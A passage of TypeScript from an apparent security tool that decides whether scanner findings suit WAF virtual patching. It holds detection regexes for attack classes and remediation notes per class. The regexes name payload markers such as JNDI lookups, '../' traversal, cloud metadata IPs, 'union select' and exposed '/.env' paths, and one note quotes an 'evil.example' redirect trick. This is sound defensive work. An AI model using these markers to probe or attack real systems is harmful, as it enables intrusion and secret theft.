    summary: 'HTTP/2 Rapid Reset stream cancellation flood',
  },
  'CVE-2023-25690': {
    summary: 'Apache HTTP Server mod_proxy request splitting vulnerability',
  },
});

function isDevOrTestScoped(
  finding: WafFindingInput,
  context: WafExtractedContext,
  combinedLower: string
): boolean {
  const evidence = unwrapObject(finding.evidence);
  const location = unwrapObject(finding.location);
  const scopeVal = (
    readStringField(evidence, ['scope', 'dependency_scope']) ??
    readStringField(location, ['scope', 'dependency_scope']) ??
    ''
  ).toLowerCase();
  if (
    scopeVal === 'dev' ||
    scopeVal === 'development' ||
    scopeVal === 'test' ||
    scopeVal === 'testing' ||
    scopeVal === 'build' ||
    evidence['dev_only'] === true ||
    evidence['is_dev_dependency'] === true
  ) {
    return true;
  }

  const pkgLower = (context.package_name ?? '').toLowerCase();
  if (pkgLower && DEV_OR_BUILD_ONLY_PACKAGES.has(pkgLower)) {
    return true;
  }

  const isDepRule =
    /^(?:osv|trivy_vuln|trivy-vuln|sbom|dependabot|npm|pypi|cargo|go_vuln|sca)[:_-]/i.test(
      finding.rule_id
    ) ||
    finding.asset_kind === 'package' ||
    /\b(?:dev-only|dev dependency|devdependencies|test-only|test dependency|build-time only)\b/.test(
      combinedLower
    );

  if (
    isDepRule &&
    /\b(?:dev-only|dev dependency|devdependencies|test-only|test dependency|build-time only|cli-only|local test runner)\b/.test(
      combinedLower
    )
  ) {
    return true;
  }

  if (
    isDepRule &&
    context.source_file !== null &&
    /(?:^|\/)(?:test|tests|__tests__|fixtures|e2e|scripts)\//i.test(context.source_file) &&
    !context.route_path
  ) {
    return true;
  }

  return false;
}

function classifyHttpAttackClass(
  finding: WafFindingInput,
  context: WafExtractedContext,
  combinedLower: string
): WafAttackClass | null {
  const ruleLower = finding.rule_id.trim().toLowerCase();

  // 1. XXE / XML external entity injection (CWE-611).
  if (
    /\b(?:cwe-611|xxe|xml[-_ ]?external[-_ ]?entity|external[-_ ]?dtd|xml[-_ ]?entity[-_ ]?injection)\b/.test(
      combinedLower
    ) ||
    /<!(?:entity|doctype)\b/i.test(combinedLower)
  ) {
    return 'xxe_xml_injection';
  }

  // 2. CRLF injection / HTTP response splitting / HTTP request smuggling (CWE-113, CWE-444).
  if (
    /\b(?:cwe-113|cwe-444|crlf|http[-_ ]?response[-_ ]?splitting|request[-_ ]?smuggling|http[-_ ]?smuggling|cl\.te|te\.cl|header[-_ ]?splitting|header[-_ ]?injection)\b/.test(
      combinedLower
    )
  ) {
    return 'crlf_header_smuggling';
  }

  // 3. GraphQL abuse (introspection, depth, batching, alias flooding).
  if (
    (/\bgraphql\b/.test(combinedLower) &&
      /\b(?:introspection|__schema|__type|depth|nesting|batch|alias|complexity|dos|abuse|unbounded|query[-_ ]?limit)\b/.test(
        combinedLower
      )) ||
    ruleLower.includes('graphql')
  ) {
    return 'graphql_abuse';
  }

  // 4. Deserialization & prototype pollution (CWE-502, CWE-1321).
  if (
    /\b(?:cwe-502|cwe-1321|deserializ\w*|prototype[-_ ]?pollution|__proto__|constructor\.prototype|objectinputstream|unsafe[-_ ]?unserialize|node-serialize|ro0ab)\b/.test(
      combinedLower
    )
  ) {
    return 'deserialization_prototype_pollution';
  }

  // 5. SSRF (CWE-918).
  if (
    /\b(?:cwe-918|ssrf|server[-_ ]?side[-_ ]?request[-_ ]?forgery|169\.254\.169\.254|169\.254\.170\.2|metadata\.google\.internal|fd00:ec2::254|imds[-_ ]?ssrf)\b/.test(
      combinedLower
    )
  ) {
    return 'ssrf';
  }

  // 6. Path traversal / LFI (CWE-22, CWE-23).
  if (
    /\b(?:cwe-22|cwe-23|path[-_ ]?traversal|directory[-_ ]?traversal|dir[-_ ]?traversal|local[-_ ]?file[-_ ]?inclusion|lfi|arbitrary[-_ ]?file[-_ ]?read)\b/.test(
      combinedLower
    ) ||
    /(?:\.\.\/|%2e%2e)/i.test(combinedLower)
  ) {
    return 'path_traversal';
  }

  // 7. Command injection / RCE / JNDI / Log4Shell / Spring4Shell / Expression injection (CWE-78/94/917).
  if (
    /\b(?:cwe-78|cwe-77|cwe-94|cwe-95|cwe-917|command[-_ ]?injection|os[-_ ]?command|shell[-_ ]?injection|exec[-_ ]?injection|log4shell|cve-2021-44228|cve-2021-45046|jndi|spring4shell|cve-2022-22965|expression[-_ ]?injection|spel[-_ ]?injection|ognl|ssti|template[-_ ]?injection|remote[-_ ]?code[-_ ]?execution)\b/.test(
      combinedLower
    ) ||
    /\$\{jndi:/i.test(combinedLower)
  ) {
    return 'command_injection_rce';
  }

  // 8. SQL injection (CWE-89).
  if (
    /\b(?:cwe-89|sql[-_ ]?injection|sqli|raw[-_ ]?sql[-_ ]?concat|sql[-_ ]?concat|tainted[-_ ]?sql|unsanitized[-_ ]?sql|union\s+select)\b/.test(
      combinedLower
    )
  ) {
    return 'sql_injection';
  }

  // 9. Cross-Site Scripting (CWE-79, CWE-80).
  if (
    /\b(?:cwe-79|cwe-80|xss|cross[-_ ]?site[-_ ]?scripting|dangerouslysetinnerhtml|unsafe[-_ ]?html|innerhtml|html[-_ ]?injection|script[-_ ]?injection)\b/.test(
      combinedLower
    )
  ) {
    return 'cross_site_scripting';
  }

  // 10. Open redirect (CWE-601).
  if (
    /\b(?:cwe-601|open[-_ ]?redirect|unvalidated[-_ ]?redirect|arbitrary[-_ ]?redirect)\b/.test(
      combinedLower
    )
  ) {
    return 'open_redirect';
  }

  // 11. Sensitive endpoint exposure (/.env, /.git, /actuator, /swagger, /debug, /metrics, backup files).
  if (
    /\b(?:sensitive[-_ ]?endpoint|exposed[-_ ]?(?:dotenv|env|git|actuator|swagger|debug|metrics|pprof|backup|phpinfo)|actuator[-_ ]?expos|swagger[-_ ]?expos|debug[-_ ]?endpoint|metrics[-_ ]?expos|backup[-_ ]?file[-_ ]?expos|directory[-_ ]?listing)\b/.test(
      combinedLower
    ) ||
    (context.route_path !== null &&
      /^\/(?:\.env|\.git|actuator|swagger|api-docs|debug|metrics|pprof|phpinfo|server-status)(?:\/|$|\.)/i.test(
        context.route_path
      )) ||
    (context.route_path !== null && SENSITIVE_HTTP_EXT_RE.test(context.route_path))
  ) {
    return 'sensitive_endpoint_exposure';
  }

  // 12. Credential stuffing / brute force / login spray / share probing / API rate abuse.
  if (
    /\b(?:cwe-307|cwe-799|credential[-_ ]?stuffing|brute[-_ ]?force|login[-_ ]?spray|password[-_ ]?spray|share[-_ ]?token[-_ ]?probing|share_verify_failed|sign_in_failed|missing[-_ ]?rate[-_ ]?limit|rate[-_ ]?limit[-_ ]?missing|rate[-_ ]?abuse|api[-_ ]?abuse|otp[-_ ]?brute|scraping[-_ ]?flood|account[-_ ]?enumeration)\b/.test(
      combinedLower
    )
  ) {
    return 'credential_stuffing_rate_abuse';
  }

  // 13. Known HTTP CVE virtual patches (check before generic auth bypass when a known HTTP CVE like CVE-2025-29927 is cited).
  if (context.cve_id && KNOWN_HTTP_CVES[context.cve_id]) {
    return 'cve_http_virtual_patch';
  }

  // 14. Auth bypass / missing auth / auth-parity / JWT alg=none / proxy header spoofing.
  if (
    ruleLower.startsWith('auth-parity:') ||
    ruleLower.startsWith('auth_parity:') ||
    /\b(?:cwe-287|cwe-306|cwe-862|cwe-863|auth[-_ ]?bypass|missing[-_ ]?auth(?:entication|orization)?|unauthenticated[-_ ]?(?:admin|internal|route|endpoint|api)|jwt[-_ ]?alg[-_ =]?none|alg=none|x-original-url|x-rewrite-url|proxy[-_ ]?header[-_ ]?spoof)\b/.test(
      combinedLower
    )
  ) {
    return 'auth_bypass_missing_auth';
  }

  // 15. CORS / CSRF guard.
  if (
    /\b(?:cwe-352|cwe-942|cors[-_ ]?(?:wildcard|misconfig|reflected|credentials|bypass)|access-control-allow-origin|wildcard[-_ ]?origin|reflected[-_ ]?origin|csrf|cross[-_ ]?site[-_ ]?request[-_ ]?forgery|missing[-_ ]?csrf)\b/.test(
      combinedLower
    )
  ) {
    return 'cors_csrf_guard';
  }

  // 16. General HTTP / web framework CVE virtual patch (only when HTTP web framework or explicit HTTP signature exists!).
  if (context.cve_id !== null) {
    const pkgLower = (context.package_name ?? '').toLowerCase();
    const mentionsHttpWebFramework =
      (pkgLower !== '' && KNOWN_HTTP_WEB_PACKAGES.has(pkgLower)) ||
      /\b(?:next\.?js|express|fastify|django|flask|fastapi|rails|spring[-_ ]?web|tomcat|apache[-_ ]?httpd|nginx|envoy|struts|wordpress|drupal|graphql|apollo[-_ ]?server|multipart\/form-data|http\/2|http[-_ ]?request|http[-_ ]?header|web[-_ ]?framework|reverse[-_ ]?proxy)\b/.test(
        combinedLower
      );
    const hasHttpSignal =
      context.route_path !== null ||
      context.header_name !== null ||
      context.content_type !== null ||
      mentionsHttpWebFramework;
    if (hasHttpSignal) {
      return 'cve_http_virtual_patch';
    }
  }

  return null;
}

function isAsciiWordCharCode(code: number): boolean {
  return (
    (code >= 0x30 && code <= 0x39) ||
    (code >= 0x41 && code <= 0x5a) ||
    (code >= 0x61 && code <= 0x7a) ||
    code === 0x5f
  );
}

/** Strictly O(n) check for word-bounded `http.../.env` on the same line (no `.*` regex). */
function hasHttpDotenvReference(text: string): boolean {
  for (const line of text.split('\n')) {
    let searchPos = 0;
    let firstHttpIdx = -1;
    while (searchPos < line.length) {
      const idx = line.indexOf('http', searchPos);
      if (idx < 0) break;
      if (idx === 0 || !isAsciiWordCharCode(line.charCodeAt(idx - 1))) {
        firstHttpIdx = idx;
        break;
      }
      searchPos = idx + 4;
    }
    if (firstHttpIdx < 0) continue;

    let envPos = firstHttpIdx + 4;
    while (envPos < line.length) {
      const envIdx = line.indexOf('/.env', envPos);
      if (envIdx < 0) break;
      const afterIdx = envIdx + 5;
      if (afterIdx >= line.length || !isAsciiWordCharCode(line.charCodeAt(afterIdx))) {
        return true;
      }
      envPos = afterIdx;
    }
  }
  return false;
}

/** Strictly O(n) check for `surface:...dotenv` on the same line (no `.*` regex). */
function hasSurfaceDotenvReference(ruleLower: string, text: string): boolean {
  if (ruleLower.startsWith('surface:') && ruleLower.includes('dotenv')) {
    return true;
  }
  for (const line of text.split('\n')) {
    let searchPos = 0;
    let firstSurfaceIdx = -1;
    while (searchPos < line.length) {
      const idx = line.indexOf('surface:', searchPos);
      if (idx < 0) break;
      if (idx === 0 || !isAsciiWordCharCode(line.charCodeAt(idx - 1))) {
        firstSurfaceIdx = idx;
        break;
      }
      searchPos = idx + 8;
    }
    if (firstSurfaceIdx < 0) continue;

    let dotenvPos = firstSurfaceIdx + 8;
    while (dotenvPos < line.length) {
      const dIdx = line.indexOf('dotenv', dotenvPos);
      if (dIdx < 0) break;
      const afterIdx = dIdx + 6;
      if (afterIdx >= line.length || !isAsciiWordCharCode(line.charCodeAt(afterIdx))) {
        return true;
      }
      dotenvPos = afterIdx;
    }
  }
  return false;
}

/**
 * Honest applicability gate deciding whether an HTTP WAF can meaningfully provide
 * a temporary edge mitigation for this finding. Never fabricates WAF rules for
 * non-HTTP classes (leaked Git secrets, CI/build scripts, host/IAM/DB posture,
 * PQC/at-rest crypto, desktop binaries, or dev/test-only dependencies).
 */
export function assessWafApplicability(
  finding: WafFindingInput,
  preExtractedContext?: WafExtractedContext
): WafApplicabilityAssessment {
  const context = preExtractedContext ?? extractWafContext(finding);
  const ruleLower = finding.rule_id.trim().toLowerCase();
  const sourceLower = (finding.source ?? '').trim().toLowerCase();
  const assetKindLower = (finding.asset_kind ?? '').trim().toLowerCase();
  const titleScrubbed = scrubSensitiveEvidence(unwrapText(finding.title));
  const descScrubbed = scrubSensitiveEvidence(unwrapText(finding.description));
  const evidenceScrubbed = scrubSensitiveEvidence(JSON.stringify(unwrapObject(finding.evidence)));
  const combinedLower =
    `${ruleLower}\n${sourceLower}\n${assetKindLower}\n${titleScrubbed}\n${descScrubbed}\n${evidenceScrubbed}`.toLowerCase();

  // Gate 1: Leaked secrets in Git history, source code, or CI artifacts.
  const isExposedHttpDotenv =
    (context.route_path !== null && /^\/(?:\.env|\.git)/i.test(context.route_path)) ||
    /\bexposed[-_ ]?(?:dotenv|env|git)[-_ ]?(?:endpoint|file)\b/.test(combinedLower) ||
    hasHttpDotenvReference(combinedLower) ||
    hasSurfaceDotenvReference(ruleLower, combinedLower);
  if (
    !isExposedHttpDotenv &&
    (/^(?:gitleaks|kingfisher|trufflehog|secrets?)[:_-]/.test(ruleLower) ||
      /\b(?:leaked[-_ ]?(?:secret|token|credential|key)|git[-_ ]?history[-_ ]?(?:secret|credential|leak)|hardcoded[-_ ]?(?:secret|credential|password|api[-_ ]?key|token)|aws[-_ ]?access[-_ ]?key[-_ ]?in[-_ ]?repo|github[-_ ]?pat[-_ ]?leaked|committed[-_ ]?private[-_ ]?key)\b/.test(
        combinedLower
      ))
  ) {
    return {
      waf_applicable: false,
      applicability_reason:
        'An HTTP WAF cannot revoke or protect secrets already exposed in source code, Git history, or build artifacts. Rotate and revoke the credential immediately and scrub exposed history.',
      attack_class: null,
      mitigation_kind: null,
      non_waf_category: 'leaked_secret',
    };
  }

  // Gate 2: PQC / HNDL / at-rest cryptography / key length checks.
  if (
    sourceLower === 'pqc' ||
    /^(?:pqc|hndl[-_]?pqc|crypto[-_]?pqc)[:_-]/.test(ruleLower) ||
    /\b(?:hndl|harvest[-_ ]?now[-_ ]?decrypt[-_ ]?later|post[-_ ]?quantum|cnsa[-_ ]?2(?:\.0)?|rsa[-_ ]?(?:1024|2048)[-_ ]?key|key[-_ ]?length[-_ ]?at[-_ ]?rest|at[-_ ]?rest[-_ ]?encryption|weak[-_ ]?(?:key[-_ ]?length|hash[-_ ]?algorithm|kdf|cipher[-_ ]?at[-_ ]?rest)|kms[-_ ]?key[-_ ]?rotation|md5[-_ ]?password[-_ ]?hash)\b/.test(
      combinedLower
    )
  ) {
    return {
      waf_applicable: false,
      applicability_reason:
        'An HTTP WAF cannot remediate cryptographic key lengths, at-rest encryption algorithms, or post-quantum (HNDL/CNSA 2.0) key exchange migration requirements.',
      attack_class: null,
      mitigation_kind: null,
      non_waf_category: 'pqc_crypto',
    };
  }

  // Gate 3: Supply-chain / build / CI / postinstall / GitHub Actions.
  if (
    assetKindLower === 'action_pin' ||
    /^(?:zizmor|actionlint|supply[-_]?chain|cicd)[:_-]/.test(ruleLower) ||
    /\b(?:postinstall|preinstall|npm[-_ ]?install[-_ ]?script|supply[-_ ]?chain[-_ ]?(?:script|build)|unpinned[-_ ]?(?:github[-_ ]?)?action|github[-_ ]?actions?[-_ ]?workflow|workflow[-_ ]?script[-_ ]?injection|typosquat|lockfile[-_ ]?integrity)\b/.test(
      combinedLower
    )
  ) {
    return {
      waf_applicable: false,
      applicability_reason:
        'An HTTP WAF only inspects inbound runtime HTTP traffic and cannot block malicious build scripts, postinstall hooks, or unpinned CI/CD actions executed during build time.',
      attack_class: null,
      mitigation_kind: null,
      non_waf_category: 'supply_chain_ci',
    };
  }

  // Gate 4: Desktop / local binary / Electron / updater checks.
  if (
    /^(?:desktop|electron|updater|local[-_]?binary)[:_-]/.test(ruleLower) ||
    /\b(?:desktop[-_ ]?(?:binary|updater|app|release)|local[-_ ]?binary[-_ ]?check|code[-_ ]?signing|macos[-_ ]?notarization|electron[-_ ]?(?:preload|nodeintegration|updater)|quarantine[-_ ]?attribute|auto[-_ ]?updater[-_ ]?signature)\b/.test(
      combinedLower
    )
  ) {
    return {
      waf_applicable: false,
      applicability_reason:
        'Desktop binary integrity, code-signing, and local workstation updater checks execute outside the reach of a server-side HTTP WAF.',
      attack_class: null,
      mitigation_kind: null,
      non_waf_category: 'desktop_local_binary',
    };
  }

  // Gate 5: Dev-only / test-only / build-only SBOM dependencies.
  if (isDevOrTestScoped(finding, context, combinedLower)) {
    return {
      waf_applicable: false,
      applicability_reason:
        'Dev-only, test-only, or build-time dependencies are not exposed to production inbound HTTP traffic and cannot be virtual-patched by a WAF. Upgrade or remove the dependency directly.',
      attack_class: null,
      mitigation_kind: null,
      non_waf_category: 'dev_test_dependency',
    };
  }

  // Gate 6: Internal-only IAM, host CIS, OS permissions, K8s RBAC, Postgres RLS/catalog.
  const isStrictlyInternalPostureRule =
    /^(?:cis|iam|host|ssh|sudoers|k8s[-_]?rbac|kube[-_]?bench|pod[-_]?security|pg|postgres|rls|catalog|security[-_]?monitor|prowler|tfsec|checkov)[:_-]/.test(
      ruleLower
    ) ||
    /\b(?:cis[-_ ]?(?:benchmark|host|linux|permission)|internal[-_ ]?only[-_ ]?iam|iam[-_ ]?(?:wildcard|overprivileged|role[-_ ]?policy|trust[-_ ]?policy)|host[-_ ]?file[-_ ]?permission|ssh[-_ ]?root[-_ ]?login|sudoers|k8s[-_ ]?rbac|privileged[-_ ]?(?:pod|container)|catalog[-_ ]?rls[-_ ]?disabled|row[-_ ]?level[-_ ]?security|security[-_ ]?definer[-_ ]?search_path|s3[-_ ]?bucket[-_ ]?encryption|ebs[-_ ]?unencrypted)\b/.test(
      combinedLower
    );

  if (isStrictlyInternalPostureRule) {
    return {
      waf_applicable: false,
      applicability_reason:
        'An HTTP WAF operates at Layer-7 HTTP ingress and cannot enforce host OS permissions, cloud IAM policies, Kubernetes RBAC, or database row-level security controls.',
      attack_class: null,
      mitigation_kind: null,
      non_waf_category: 'internal_iam_host_db',
    };
  }

  // Classify concrete HTTP/edge attack class.
  const attackClass = classifyHttpAttackClass(finding, context, combinedLower);

  // If asset is explicitly non-HTTP internal infrastructure and no clear HTTP attack class matched, reject honestly.
  const internalAssetKinds = new Set([
    'iam_principal',
    'host',
    'vm_instance',
    'k8s_cluster',
    'k8s_workload',
    'storage_bucket',
    'cloud_account',
    'database_object',
  ]);
  if (attackClass === null) {
    if (
      internalAssetKinds.has(assetKindLower) ||
      sourceLower === 'cloud_posture' ||
      sourceLower === 'posture'
    ) {
      return {
        waf_applicable: false,
        applicability_reason:
          'This infrastructure or posture finding does not present a Layer-7 HTTP request pattern that an edge WAF can safely intercept. Remediate the underlying configuration directly.',
        attack_class: null,
        mitigation_kind: null,
        non_waf_category: 'internal_iam_host_db',
      };
    }
    if (context.cve_id !== null || assetKindLower === 'package') {
      return {
        waf_applicable: false,
        applicability_reason:
          'This package or advisory finding lacks a concrete inbound HTTP request signature suitable for edge WAF virtual patching. Prioritize upgrading the affected dependency directly.',
        attack_class: null,
        mitigation_kind: null,
        non_waf_category: 'dev_test_dependency',
      };
    }
    return {
      waf_applicable: false,
      applicability_reason:
        'No concrete HTTP/Layer-7 attack vector was identified for this finding. Rather than generating an overly broad or speculative WAF rule, track and complete the root-cause fix directly.',
      attack_class: null,
      mitigation_kind: null,
      non_waf_category: 'unclassified_non_http',
    };
  }

  const mitigationKind: MitigationKind =
    attackClass === 'credential_stuffing_rate_abuse'
      ? 'rate_limit'
      : attackClass === 'sensitive_endpoint_exposure'
        ? 'edge_block'
        : 'waf_rule';

  return {
    waf_applicable: true,
    applicability_reason: buildApplicableReason(attackClass, context),
    attack_class: attackClass,
    mitigation_kind: mitigationKind,
    non_waf_category: null,
  };
}

function buildApplicableReason(attackClass: WafAttackClass, context: WafExtractedContext): string {
  const scopeNote = context.route_path
    ? `scoped to route '${context.route_path}'`
    : 'using path-generic HTTP request inspection (narrow to the affected route before enforcing)';
  const label = ATTACK_CLASS_METADATA[attackClass].label;
  return `Inbound HTTP edge traffic for ${label} can be temporarily filtered at the WAF layer (${scopeNote}) to reduce immediate external exposure while the root-cause code or configuration fix is implemented.`;
}

// ---------------------------------------------------------------------------
// Attack-Class Metadata, False-Positive Risk, Coverage Gaps, & Follow-Ups
// ---------------------------------------------------------------------------

interface AttackClassSpec {
  readonly label: string;
  readonly shortSlug: string;
  readonly baseFalsePositiveRisk: FalsePositiveRisk;
  readonly remediationKind: RemediationKind;
  readonly falsePositiveNotes: readonly string[];
  readonly coverageGaps: readonly string[];
  readonly rootCauseTemplate: string;
  readonly fixPlanTemplate: string;
  readonly verificationTemplate: string;
}

const ATTACK_CLASS_METADATA: Readonly<Record<WafAttackClass, AttackClassSpec>> = Object.freeze({
  sql_injection: {
    label: 'SQL injection (CWE-89)',
    shortSlug: 'sqli',
    baseFalsePositiveRisk: 'medium',
    remediationKind: 'code_fix',
    falsePositiveNotes: [
      'Free-text search inputs, SQL documentation editors, or analytics query fields can match SQL keyword signatures.',
      'Validate in audit/log mode across real traffic before promoting to block mode.',
    ],
    coverageGaps: [
      'Cannot catch second-order SQL injection already persisted in database tables.',
      'JSON-nested, encoded, or blind boolean/timing payloads may evade signature matching.',
      'Does not remediate raw SQL concatenation or protect internal east-west calls bypassing the edge WAF.',
    ],
    rootCauseTemplate:
      'Untrusted HTTP input reaches a SQL statement without strict parameterization or query-builder binding.',
    fixPlanTemplate:
      'Replace string concatenation/interpolation in database queries with parameterized queries or prepared statements, enforce strict schema validation on input types, and verify least-privilege DB roles.',
    verificationTemplate:
      'Confirm parameterized query unit/integration tests pass, run Panoptes static scan (`opengrep`) with zero remaining SQLi hits on the affected file/route, and retire the temporary WAF rule.',
  },
  cross_site_scripting: {
    label: 'Cross-site scripting (CWE-79)',
    shortSlug: 'xss',
    baseFalsePositiveRisk: 'medium',
    remediationKind: 'code_fix',
    falsePositiveNotes: [
      'Rich-text editors, Markdown previews, or CMS endpoints accepting HTML snippets may trigger XSS signatures.',
      'Scope the rule to the affected route/parameter and observe in audit mode for 24-72 hours.',
    ],
    coverageGaps: [
      'Cannot intercept DOM-based XSS payloads delivered strictly inside client-side URL hash fragments (#...) that never reach the edge.',
      'Does not sanitize stored XSS payloads already persisted in storage or defend against browser mutation-XSS quirks.',
      'Does not replace contextual output encoding or a strict Content-Security-Policy.',
    ],
    rootCauseTemplate:
      'Untrusted input is rendered into an HTML, attribute, or script sink without contextual escaping or allowlisted HTML sanitization.',
    fixPlanTemplate:
      'Eliminate unsafe sinks (`innerHTML`, `dangerouslySetInnerHTML`, unescaped template interpolation), apply contextual output encoding or an audited sanitizer, and enforce a strict Content-Security-Policy.',
    verificationTemplate:
      'Verify XSS regression tests escape `<script>` / event-handler payloads cleanly, re-run Panoptes code scan confirming the finding is absent, and retire the temporary WAF rule.',
  },
  ssrf: {
    label: 'Server-side request forgery (CWE-918)',
    shortSlug: 'ssrf',
    baseFalsePositiveRisk: 'low',
    remediationKind: 'code_fix',
    falsePositiveNotes: [
      'Diagnostic or infrastructure inventory endpoints that intentionally submit internal hostnames or IP ranges may match.',
      'Restrict to the URL-accepting route/parameter and stage in audit mode first.',
    ],
    coverageGaps: [
      'Cannot stop DNS rebinding, HTTP 302 redirects from attacker-controlled public domains to internal IPs, or alternate IP encodings (octal/hex/IPv6-mapped).',
      'Does not enforce outbound egress controls or IMDSv2 hop limits on the application host.',
      'Does not protect internal job workers executing outbound fetches without traversing the edge WAF.',
    ],
    rootCauseTemplate:
      'Server-side outbound HTTP client fetches user-controlled URLs without host allowlists, redirect blocking, and resolved DNS IP range validation.',
    fixPlanTemplate:
      'Enforce explicit HTTPS + domain allowlists, disable or re-validate every redirect hop, resolve DNS before connecting and block private/loopback/link-local/metadata IPv4 and IPv6 ranges, and enforce IMDSv2.',
    verificationTemplate:
      'Verify SSRF guard unit tests reject `169.254.169.254`, `127.0.0.1`, `[::1]`, RFC1918, and redirect-to-metadata probes, re-run Panoptes scan, and retire the temporary WAF rule.',
  },
  path_traversal: {
    label: 'Path traversal / LFI (CWE-22)',
    shortSlug: 'path-traversal',
    baseFalsePositiveRisk: 'low',
    remediationKind: 'code_fix',
    falsePositiveNotes: [
      'Rarely triggers on standard APIs, though endpoints passing relative Git diff paths or file globs in query parameters may match.',
      'Observe in audit mode first before blocking.',
    ],
    coverageGaps: [
      'Double-encoded, Unicode overlong, or backend-specific path separators can bypass edge normalization if origin decoding differs.',
      'Cannot prevent symlink traversal or archive-extraction Zip Slip inside backend workers.',
      'Does not replace canonical path resolution against an allowlisted base directory.',
    ],
    rootCauseTemplate:
      'User-supplied file or path input is joined into filesystem operations without canonical root containment or opaque ID mapping.',
    fixPlanTemplate:
      'Map file downloads to opaque IDs or validate resolved `path.resolve(baseDir, input)` stays strictly within `baseDir` (rejecting symlinks and `..` segments), and enforce strict filename allowlists.',
    verificationTemplate:
      'Confirm path-containment tests reject `../`, `%2e%2e%2f`, absolute paths, and symlink escapes, re-run Panoptes scan with zero hits, and retire the temporary WAF rule.',
  },
  command_injection_rce: {
    label: 'Command / expression injection & RCE (CWE-78/94)',
    shortSlug: 'cmd-rce',
    baseFalsePositiveRisk: 'medium',
    remediationKind: 'code_fix',
    falsePositiveNotes: [
      'Developer tools, CI webhook payloads, or code-snippet endpoints containing shell metacharacters or `${...}` syntax can trigger matches.',
      'Start in audit/log mode and restrict to the affected endpoint before blocking.',
    ],
    coverageGaps: [
      'Obfuscated shell/expression payloads, base64-wrapped arguments, or multi-step payloads in JSON/multipart bodies can bypass edge regexes.',
      'Does not eliminate unsafe `exec`/`eval`/template execution or upgrade vulnerable logging/framework libraries (e.g. Log4j/Spring).',
      'Does not protect internal queues or non-HTTP workers invoking the vulnerable code path.',
    ],
    rootCauseTemplate:
      'Untrusted input reaches an OS command shell, dynamic code evaluator, or unsafe template/JNDI expression parser.',
    fixPlanTemplate:
      'Replace shell invocation with `execFile`/`spawn` using argument arrays and `shell: false`, remove dynamic expression/JNDI evaluation on untrusted data, and upgrade any vulnerable framework packages.',
    verificationTemplate:
      'Verify unit tests pass with metacharacter and expression inputs treated strictly as data, confirm Panoptes scanner and dependency checks pass clean, and retire the temporary WAF rule.',
  },
  xxe_xml_injection: {
    label: 'XML external entity (XXE) injection (CWE-611)',
    shortSlug: 'xxe',
    baseFalsePositiveRisk: 'low',
    remediationKind: 'code_fix',
    falsePositiveNotes: [
      'Legitimate XML uploads containing benign `<!DOCTYPE` declarations (such as SVG or legacy SOAP schemas) may match.',
      'Stage in audit mode and verify XML partner integrations before enabling block mode.',
    ],
    coverageGaps: [
      'Compressed, chunked, UTF-16/UTF-32 encoded, or multipart-embedded XML bodies exceeding WAF body inspection limits can bypass edge inspection.',
      'Cloud Armor CEL rules cannot inspect arbitrary XML request bodies beyond preconfigured WAF signatures.',
      'Does not disable external entity resolution inside backend XML parsers or offline document processors.',
    ],
    rootCauseTemplate:
      'Backend XML parser permits DOCTYPE declarations or external entity/DTD resolution on untrusted XML input.',
    fixPlanTemplate:
      'Disable DOCTYPE declarations and external entity/DTD loading in every XML parser configuration (e.g. `disallow-doctype-decl`, `defusedxml`), or migrate the endpoint to JSON.',
    verificationTemplate:
      'Confirm XML parser integration tests reject `<!DOCTYPE` / `<!ENTITY` payloads without outbound network or file access, re-run Panoptes scan, and retire the temporary WAF rule.',
  },
  auth_bypass_missing_auth: {
    label: 'Authentication / authorization bypass',
    shortSlug: 'auth-bypass',
    baseFalsePositiveRisk: 'high',
    remediationKind: 'code_fix',
    falsePositiveNotes: [
      'Blocking or gating a route at the edge can disrupt legitimate health checks, webhooks, or unauthenticated callbacks if route scope is imprecise.',
      'Header-spoofing blocks (`X-Original-URL`, `X-Rewrite-URL`) have low false-positive risk, whereas edge access blocks on routes require careful allowlist review.',
    ],
    coverageGaps: [
      'A WAF cannot evaluate application-level tenant ownership, object-level authorization (BOLA/IDOR), or fine-grained RBAC rules.',
      'Cannot protect internal service-to-service traffic calling the origin directly without traversing the edge.',
      'Header stripping/blocking mitigates proxy-header bypasses only; missing auth middleware or broken JWT verification remains vulnerable until patched in code.',
    ],
    rootCauseTemplate:
      'Sensitive route lacks mandatory authentication/authorization middleware, trusts spoofable proxy headers, or accepts insecure token algorithms (`alg=none`).',
    fixPlanTemplate:
      'Attach central authentication and authorization middleware to the route, pin explicit JWT signature algorithms, reject untrusted rewrite headers at the reverse proxy, and add dual-principal authorization tests.',
    verificationTemplate:
      'Confirm unauthenticated and cross-tenant requests return 401/403 in integration tests, re-run Panoptes `auth-parity` analyzer with zero hits, and retire the temporary WAF rule.',
  },
  credential_stuffing_rate_abuse: {
    label: 'Credential stuffing / brute force / rate abuse',
    shortSlug: 'rate-abuse',
    baseFalsePositiveRisk: 'medium',
    remediationKind: 'config_hardening',
    falsePositiveNotes: [
      'Corporate NAT gateways, mobile carrier CGNAT, or automated CI monitors sharing one egress IP can trigger per-IP rate limits.',
      'Start in audit/log/dry-run mode to calibrate per-minute thresholds and prefer managed challenge over hard 403/429 blocks on login routes.',
    ],
    coverageGaps: [
      'Distributed residential-proxy botnets can stay beneath per-IP rate thresholds.',
      'Does not prevent replay of already-stolen session tokens or replace per-account lockout, MFA/passkeys, and breached-password checks.',
    ],
    rootCauseTemplate:
      'Authentication, share-verification, or public API route lacks bounded rate limiting, exponential backoff, and brute-force throttling.',
    fixPlanTemplate:
      'Implement application-level rate limiting keyed by account/token and IP, enforce MFA/passkeys and constant-time credential verification, and add lockout/alert telemetry.',
    verificationTemplate:
      'Verify automated burst tests trigger application-layer 429 responses and security telemetry without relying on edge rate limits, then tune or retire the temporary WAF rule.',
  },
  open_redirect: {
    label: 'Open redirect (CWE-601)',
    shortSlug: 'open-redirect',
    baseFalsePositiveRisk: 'medium',
    remediationKind: 'code_fix',
    falsePositiveNotes: [
      'OAuth/OIDC callback endpoints that legitimately pass allowlisted absolute `redirect_uri` values will match external-scheme redirect filters.',
      'Scope strictly to the vulnerable route/parameter and audit matching URLs for 24-72 hours before enforcing.',
    ],
    coverageGaps: [
      'Protocol-relative (`//evil.example`), backslash (`\\\\evil.example`), `@`-authority, or double-encoded redirect tricks may evade naive pattern checks.',
      'Does not fix application redirect validation logic or protect internal redirect helpers.',
    ],
    rootCauseTemplate:
      'Application redirects users using an unvalidated query or body parameter without restricting targets to relative paths or an explicit allowlist of origins.',
    fixPlanTemplate:
      'Restrict redirect targets to safe relative paths (starting with a single `/` and not `//` or `/\\`) or match parsed `URL.origin` against an explicit static allowlist.',
    verificationTemplate:
